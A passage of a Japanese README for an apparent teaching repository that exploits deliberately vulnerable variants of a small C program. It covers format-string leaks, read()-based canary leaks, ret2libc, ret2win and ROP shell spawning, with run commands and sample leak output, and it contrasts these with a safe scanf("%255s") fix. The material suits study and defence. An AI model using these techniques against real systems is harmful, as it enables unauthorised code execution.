| **`hello`** | （素のまま） | **フル** | リーク口が無く **RCE 不可 ❌**（abort 止まり） | `exploit_default.py` |
| `hello_fmt` | `printf("%s\n",buf)`→**`printf(buf)`** | フル | 書式文字列で leak→ret2libc ✅ | `exploit_fmt.py` |
| `hello_read` | `scanf("%s")`→**`read(0,buf,512)`** | フル | **書式バグ無し**でも NUL 非終端 leak→ret2libc ✅ | `exploit_read.py` |
| `hello_win` | `win(){system("/bin/sh");}` 追加 | カナリア/PIE 無効 | ret2win で ✅ | `exploit_win.py` |
| `hello_safe` | `scanf("%s")`→**`scanf("%255s")`** | フル | **溢れない＝攻略不能 ✅(防御成功)** | — |
| `hello_global` | `buf` を**グローバル**に | フル | カナリア対象外。溢れるが SIGSEGV 止まり | — |
| （`gets`） | `gets(buf)` を使いたい | — | **GCC 15/C23 がコンパイル拒否**（使えない） | — |

このマトリクスから読み取れる「パターンごとの教訓」:

### 入力 API が攻撃可能性を左右する
- **`scanf("%s")`（`hello`）** … NUL 終端する＆出力が安全 echo なので、フル防御下では leak 口が無く詰む。
- **`read()`（`hello_read`）** … NUL 終端**しない**。同じ安全 echo `printf("%s\n",buf)` のままでも、
  カナリアの LSB(0x00) を上書きして溢れさせると `printf("%s")` がカナリア上位 7 バイトや saved RIP(=libc) を
  そのまま漏らす。**書式文字列バグが無くても、入力 API を `read` にしただけでデフォルト防御フルが陥落**する。
  ```console
  $ make hello_read && python3 exploit_read.py
  [+] leaked canary = 0x294d5f9aae3d4800
  [+] libc base     = 0x781991e00000
  [+] ... 対話シェル: uid=... / atom / PWNED_READ_NOFMT
  ```
- **`scanf("%255s")`（`hello_safe`）** … フィールド幅で 255 文字に制限。5000 バイト入れても切り詰められ、
  オーバーフローが起きない＝**これが正しい修正**。
- **`gets`** … そもそも GCC 15 / C23 ではコンパイルが通らず使えない（言語側で根絶された危険関数）。

### 出力（リーク面）が次の鍵
`hello`（安全 echo・リーク無し）と `hello_fmt`（`printf(buf)`・リーク有り）の対比は前章のとおり。
**メモリ破壊バグが同じでも、「情報が漏れるか」で結果が真逆**になる。

### バックドア関数があれば leak すら要らない
`hello_win` は `system("/bin/sh")` を持つ `win()` を含む。PIE/カナリアを無効にした前提なら、
オーバーフローで saved RIP を `win` に向けるだけ（`ret2win`）。`system` の 16 バイト整列のため `ret` を 1 つ挟む。
```console
$ make hello_win && python3 exploit_win.py
[+] PWNED_RET2WIN ... uid=... SHELL_VIA_RET2WIN / win() 到達 & シェル: True
```
（デフォルトの PIE 有効ならガジェット同様 `win` のアドレスも毎回変わるので、結局リークが要る。）

### カナリアは「スタックの配列」しか守らない
`hello_global` は `buf` をグローバル(.bss)に移しただけ。`main` にはカナリアが入らず、溢れても
`*** stack smashing detected ***` は出ない。代わりに隣の `.bss` を壊し、最後は未マップ領域で **SIGSEGV**。
Full RELRO で GOT も書けないため、ここから RCE に持ち込むのは別途難しい。

> まとめ: **同じ「`buf` を溢れさせるバグ」でも、`入力 API × 出力 × 防御 × バッファ位置 × バックドア` の
> 組み合わせ次第で、結果は「一撃 RCE」から「コンパイルすら通らない／溢れない／abort 止まり」まで全域に散らばる。**
> 「脆弱な `scanf` は本当に脆弱か？」の答えは、この表全体です。

## ビルドと実行

```console
$ make                 # hello をビルド（保護あり・通常ビルド）
$ ./hello              # 標準入力から読み取って echo

$ make hello_vuln      # 検証用の脆弱バイナリ（カナリア無効・NX無効・PIE無効）
$ python3 exploit.py   # ASLR 無効化(aslr=False)で hello_vuln を攻略し /bin/sh を起動

$ make hello_vuln_aslr # hello.c + gadgets.S（ガジェット供給）をリンク（NX 無効）
$ python3 exploit_aslr.py        # ★ ASLR 有効のまま /bin/sh を起動（突破口 A）
$ python3 exploit_aslr.py --leak # ASLR 有効のまま libc アドレスをリーク（突破口 B）

$ make hello_vuln_nx   # さらに NX も有効にした検証用
$ python3 exploit_aslr.py --nx   # ★ NX+ASLR 両有効のまま対話シェル（突破口 C）

$ python3 exploit_default.py     # デフォルト防御フルの hello が RCE 不可なことを実証

$ make hello_fmt       # printf(buf) の書式文字列バグ版（デフォルト防御フル）
$ python3 exploit_fmt.py         # ★ 防御フルのまま リーク→ret2libc で対話シェル

$ make variants        # 検証用バイナリを一括ビルド（下記の各種パターン）
$ python3 exploit_read.py        # read()版: 書式バグ無し・防御フルでも leak→ret2libc ✅
$ python3 exploit_win.py         # ret2win: バックドア win() に飛ばす ✅
$ python3 -c 'print("A"*5000)' | ./hello_safe    # scanf(%255s): 溢れない（正常終了）
$ python3 -c 'print("A"*5000)' | ./hello_global  # グローバルbuf: カナリア対象外→SIGSEGV

$ make clean           # 生成物を削除
```

- `hello` … 通常ビルド。Full RELRO/Canary/NX/PIE が有効で、`exploit_default.py` のとおり RCE には届きません。
- `hello_vuln` … 緩和策を外した検証用。`exploit.py` の標的。
- `hello_vuln_aslr` … `hello.c` に手を加えず `gadgets.S` をリンクした検証用（NX 無効）。`exploit_aslr.py` の標的。
- `hello_vuln_nx` … さらに NX も有効にした検証用。`exploit_aslr.py --nx` の標的。
- `hello_fmt` … `printf(buf)` の書式文字列バグ版（デフォルト防御フル）。`exploit_fmt.py` の標的。
- `hello_read` … 入力を `read(0,buf,512)` に変えた版（デフォルト防御フル）。`exploit_read.py` の標的。
- `hello_safe` … `scanf("%255s")` で溢れない**正しい修正版**。攻略は成立しません。
- `hello_win` … `system("/bin/sh")` を呼ぶバックドア `win()` 入り（カナリア/PIE 無効）。`exploit_win.py` の標的。
- `hello_global` … `buf` をグローバル(.bss)に置いた版。カナリア非対象で、溢れると SIGSEGV。
- `exploit.py` … gdb で特定したオフセット (264) を使い、`jmp rsp` + シェルコードで `/bin/sh -c` を起動します（ASLR 無効）。
- `exploit_aslr.py` … ASLR 有効のまま攻略。既定=突破口 A（固定 `jmp rsp`）、`--leak`=突破口 B（puts リーク）、`--nx`=突破口 C（NX も有効・リーク→生 read→execve syscall で対話シェル）。
- `exploit_default.py` … デフォルト防御フルの `hello` に対し、カナリア abort とリーク不能（`scanf` の null 終端）を実測で示します。
- `exploit_fmt.py` … デフォルト防御フルの `hello_fmt` を、書式文字列リーク（カナリア+libc）→ ret2libc で攻略し対話シェルを取得。
- `exploit_read.py` … デフォルト防御フルの `hello_read` を、`read` の非 NUL 終端による leak（カナリア+libc）→ ret2libc で攻略。
- `exploit_win.py` … `hello_win` のバックドア `win()` へ飛ばす ret2win（16B 整列の `ret` 付き）。
- `gadgets.S` … `hello.c` に無い ROP ガジェット（`pop rdi/rsi/rax/rdx/rsp` / `jmp rsp` / `syscall`）を供給する補助コード。

## 参考リンク

- [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- [CWE-120: Buffer Copy without Checking Size of Input](https://cwe.mitre.org/data/definitions/120.html)
- [pwntools](https://docs.pwntools.com/)
- [ROPgadget](https://github.com/JonathanSalwan/ROPgadget) / [ropper](https://github.com/sashs/Ropper)
- [pwndbg](https://github.com/pwndbg/pwndbg) — GDB 拡張

> **再掲の注意:** 本リポジトリのエクスプロイト手法は、自分が所有・管理する環境での学習および検証に限って使用してください。
